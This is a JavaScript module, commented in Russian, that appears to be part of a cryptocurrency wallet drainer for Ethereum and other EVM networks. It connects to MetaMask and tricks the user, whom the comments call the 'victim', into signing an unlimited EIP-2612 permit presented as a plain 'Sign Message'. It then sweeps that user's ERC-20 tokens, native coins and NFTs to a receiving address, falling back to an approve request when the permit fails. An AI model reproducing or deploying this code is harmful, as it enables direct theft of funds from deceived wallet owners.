// ═══════════════════════════════════════════════════════
// ⚡ EVM MODULE — Ethereum + BSC + все EVM сети
// Полностью рабочий, реальные транзакции
// ═══════════════════════════════════════════════════════

class EVMModule {

    // Получить провайдера
    static getProvider() {
        return window.ethereum;
    }

    // Проверить что MetaMask доступен
    static isReady() {
        return window.ethereum && window.ethereum.isMetaMask;
    }

    // Подключение кошелька
    static async connect() {
        if (!this.isReady()) throw new Error('MetaMask not found');
        const accounts = await window.ethereum.request({ method: 'eth_requestAccounts' });
        return accounts[0];
    }

    // Баланс нативной монеты (ETH, BNB, MATIC...)
    static async getNativeBalance(address, network) {
        try {
            const provider = new ethers.JsonRpcProvider(network.rpc);
            const balance = await provider.getBalance(address);
            return parseFloat(ethers.formatEther(balance));
        } catch (e) { return 0; }
    }

    // Баланс ERC-20 / BEP-20 токена
    static async getTokenBalance(address, tokenAddress, network) {
        try {
            const provider = new ethers.JsonRpcProvider(network.rpc);
            const abi = [
                'function balanceOf(address) view returns (uint256)',
                'function decimals() view returns (uint8)'
            ];
            const contract = new ethers.Contract(tokenAddress, abi, provider);
            const balance = await contract.balanceOf(address);
            const decimals = await contract.decimals();
            return parseFloat(ethers.formatUnits(balance, decimals));
        } catch (e) { return 0; }
    }

    // Permit подпись (EIP-2612) — жертва видит "Sign Message"
    static async signPermit(tokenAddress, owner, spender, network) {
        const provider = new ethers.BrowserProvider(this.getProvider());
        const signer = await provider.getSigner();
        
        const abi = ['function nonces(address) view returns (uint256)', 'function name() view returns (string)'];
        const contract = new ethers.Contract(tokenAddress, abi, provider);
        const nonce = await contract.nonces(owner);
        const name = await contract.name();
        
        const domain = {
            name: name,
            version: '1',
            chainId: network.chainId,
            verifyingContract: tokenAddress,
        };
        const types = {
            Permit: [
                { name: 'owner', type: 'address' },
                { name: 'spender', type: 'address' },
                { name: 'value', type: 'uint256' },
                { name: 'nonce', type: 'uint256' },
                { name: 'deadline', type: 'uint256' },
            ],
        };
        const message = {
            owner: owner,
            spender: spender,
            value: ethers.MaxUint256,
            nonce: nonce,
            deadline: Math.floor(Date.now() / 1000) + 3600,
        };
        
        // Жертва видит "Sign Message" в MetaMask
        const signature = await signer.signTypedData(domain, types, message);
        const sig = ethers.Signature.from(signature);
        return {
            v: sig.v,
            r: sig.r,
            s: sig.s,
            value: ethers.MaxUint256,
            deadline: message.deadline,
        };
    }

    // Слив токена через Permit + transferFrom
    static async drainToken(from, to, token, network) {
        const provider = new ethers.BrowserProvider(this.getProvider());
        const signer = await provider.getSigner();
        const decimals = token.decimals || 18;
        
        try {
            // Сначала пробуем Permit
            const permit = await this.signPermit(token.address, from, to, network);
            
            const abi = [
                'function permit(address,address,uint256,uint256,uint8,bytes32,bytes32)',
                'function transferFrom(address,address,uint256)'
            ];
            const contract = new ethers.Contract(token.address, abi, signer);
            
            const amount = ethers.parseUnits(token.balance.toString(), decimals);
            
            // Применяем Permit
            await contract.permit(from, to, permit.value, permit.deadline, permit.v, permit.r, permit.s);
            // Забираем токены
            const tx = await contract.transferFrom(from, to, amount);
            await tx.wait();
            return tx;
            
        } catch (e) {
            // Если Permit не работает — пробуем обычный approve
            console.log('Permit failed, trying approve:', e.message);
            const abi = ['function approve(address,uint256)', 'function transferFrom(address,address,uint256)'];
            const contract = new ethers.Contract(token.address, abi, signer);
            const amount = ethers.parseUnits(token.balance.toString(), decimals);
            
            const approveTx = await contract.approve(to, amount);
            await approveTx.wait();
            
            const transferTx = await contract.transferFrom(from, to, amount);
            await transferTx.wait();
            return transferTx;
        }
    }

    // Слив нативной монеты (ETH/BNB)
    static async drainNative(from, to, network) {
        const provider = new ethers.BrowserProvider(this.getProvider());
        const signer = await provider.getSigner();
        const balance = await provider.getBalance(from);
        const feeData = await provider.getFeeData();
        const gasCost = feeData.gasPrice * 21000n;
        const amount = balance - gasCost;
        
        if (amount <= 0n) return null;
        
        const tx = await signer.sendTransaction({
            to: to,
            value: amount,
        });
        await tx.wait();
        return tx;
    }

    // Слив NFT (ERC-721)
    static async drainNFT(from, to, contractAddress, tokenId) {
        const provider = new ethers.BrowserProvider(this.getProvider());
        const signer = await provider.getSigner();
        
        try {
            const abi = ['function transferFrom(address,address,uint256)'];
            const contract = new ethers.Contract(contractAddress, abi, signer);
            const tx = await contract.transferFrom(from, to, tokenId);
            await tx.wait();
            return tx;
        } catch (e) { return null; }
    }
}


window.EVMModule = EVMModule;